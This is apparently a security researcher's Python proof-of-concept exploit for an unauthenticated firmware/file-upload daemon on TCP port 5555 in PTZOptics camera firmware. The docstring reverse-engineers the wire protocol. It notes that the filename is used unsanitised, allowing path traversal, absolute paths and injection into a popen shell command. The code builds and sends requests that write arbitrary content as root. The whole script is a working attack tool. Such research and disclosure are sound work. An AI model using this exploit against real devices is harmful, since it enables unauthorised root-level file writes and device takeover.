#!/usr/bin/env python3
"""PoC for B05-07 - PTZOptics `upgrade` daemon: unauthenticated firmware/file push on TCP 5555.

Target: /home/upgrade in V600S_F2.HI_V6.3.29_24M_20250507.img (ARM, uClibc), running as root.
The daemon binds 0.0.0.0:5555 (init_tcpsocket, VA 0x9be8) and, for every accepted connection,
receives one 0x910-byte request block (thread 0x19144, recv(...,0x910,MSG_WAITALL)) and dispatches
on request byte 0 (unpack(), VA 0xe5ec, jump table 0xe968).  Byte 'D' (0x44) selects the
"download request" handler (VA 0x10fd0, upgrade.c line 2389).  No credential, token or
challenge is ever requested or checked anywhere on this path.

Wire format of a 'D' request (reverse engineered from the handler):

  request block  exactly 0x910 (2320) bytes
     +0x000  u8    command = 'D'
     +0x004  u32   file size, little-endian
     +0x008  u32   must be 1
     +0x010  char  srcfilename, NUL-terminated. The handler strcat()s it into an EMPTY buffer
                   (0x11088) and fopen()s the result "wb" after mkdir -p of every '/'
                   component (0xd41c): the daemon runs as root with cwd /home, so the name is
                   used verbatim - relative to /home, with "../", or absolute - no sanitising.
                   It is also pasted into the shell command of md5_verify(): "/usr/bin/md5sum "
                   + srcfilename (popen, 0xc26c-0xc27c).
     +0x110  char  MD5 hex string that the CLIENT claims for the content
  reply #1       exactly 0x910 bytes: u32 'D' @+0, u32 status @+8 = 3 (ready), "coco" @+0x10
  payload        `size` raw bytes (for size 0 the client must half-close: the receive loop
                 is do-while and blocks in recv() until EOF)
  reply #2       exactly 0x910 bytes, status 4 = "md5 verify succeed" (0x4c304),
                 status 5 = "destfile md5 verify failed" (0x4c330)

The only integrity gate is md5_verify() (VA 0xc198): popen("/usr/bin/md5sum <file>") compared
with the client-supplied string - there is no signature and no secret.

Usage (lab only - never against a device you do not own):
  poc_5555.py --host 127.0.0.1 --port 5555 --name poc.img --content "hello" [--md5 auto|wrong|<hex>]
"""
import argparse
import hashlib
import re
import socket
import struct
import sys

BLOCK = 0x910


def build_request(name, data, md5=None):
    """Return the 0x910-byte 'D' request block and the payload bytes."""
    if isinstance(name, str):
        name = name.encode()
    if isinstance(data, str):
        data = data.encode()
    if md5 in (None, "auto"):
        digest = hashlib.md5(data).hexdigest()
    elif md5 == "wrong":
        digest = "0" * 32
    else:
        digest = md5
    blk = bytearray(BLOCK)
    blk[0] = ord("D")
    struct.pack_into("<I", blk, 4, len(data))
    struct.pack_into("<I", blk, 8, 1)
    assert len(name) < 0x100 and len(digest) == 32
    blk[0x10:0x10 + len(name)] = name
    blk[0x110:0x110 + 32] = digest.encode()
    return bytes(blk), data, digest


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            break
        buf += chunk
    return buf


def parse_reply(block):
    """Decode a 0x910-byte reply block (observed on the wire, builder 0xa1b8):
    +0x00 u32 command letter ('D')  +0x04 u32 4  +0x08 u32 status (3 ready, 4 md5 ok, 5 md5
    mismatch)  +0x10 "coco"  +0x110 "coco"  (rest zero)."""
    if len(block) < BLOCK:
        return {"len": len(block)}
    cmd, _, status, _ = struct.unpack_from("<4I", block, 0)
    return {"len": len(block), "cmd": chr(cmd), "status": status, "magic": block[0x10:0x14].decode("latin1")}


def push(host, port, name, data, md5=None, timeout=10.0, log=print):
    """Send one unauthenticated 'D' request. Returns a dict with both replies."""
    req, payload, digest = build_request(name, data, md5)
    res = {"request": {"name": name if isinstance(name, str) else name.decode(),
                       "size": len(payload), "client_md5": digest,
                       "block_len": len(req), "sent_credentials": False}}
    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(timeout)
    try:
        log("[*] TCP connect %s:%d - OK (no banner, no auth prompt)" % (host, port))
        log("[>] request block: cmd='D' size=%d flag=1 srcfilename=%r srcmd5=%s (%d bytes)"
            % (len(payload), name, digest, len(req)))
        s.sendall(req)
        r1 = recv_exact(s, BLOCK)
        res["reply1"] = r1
        res["reply1_decoded"] = parse_reply(r1)
        log("[<] reply #1: %s" % res["reply1_decoded"])
        if payload:
            s.sendall(payload)
        else:
            # size 0: the daemon's receive loop is do-while, it blocks in recv() until EOF
            s.shutdown(socket.SHUT_WR)
        r2 = recv_exact(s, BLOCK)
        res["reply2"] = r2
        res["reply2_decoded"] = parse_reply(r2)
        log('[<] reply #2: %s   (status 3 = ready, 4 = md5 ok, 5 = md5 mismatch)' % res["reply2_decoded"])
    finally:
        s.close()
    return res


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", required=True, help="camera IP (or 127.0.0.1 hostfwd of the emulated guest)")
    ap.add_argument("--port", type=int, default=5555)
    ap.add_argument("--name", required=True, help="srcfilename, e.g. poc_cwd.txt, ../dev/x.img or /etc/x")
    ap.add_argument("--content", default="PTZOPTICS-B05-07 UNAUTHENTICATED WRITE PROOF\\n",
                    help="payload text (\\n is expanded)")
    ap.add_argument("--content-file", help="read the payload from this file instead")
    ap.add_argument("--md5", default="auto", help="auto | wrong | <32 hex chars> (default: MD5 of the payload)")
    a = ap.parse_args()
    if a.content_file:
        data = open(a.content_file, "rb").read()
    else:
        data = a.content.encode().decode("unicode_escape").encode()
    out = push(a.host, a.port, a.name, data, a.md5)
    print("reply #1 decoded: %s   (status 3 = ready to receive)" % out["reply1_decoded"])
    print("reply #2 decoded: %s   (status 4 = md5 verify succeed, 5 = destfile md5 verify failed)" % out["reply2_decoded"])
    return 0 if out["reply2_decoded"].get("status") == 4 else 1


if __name__ == "__main__":
    sys.exit(main())
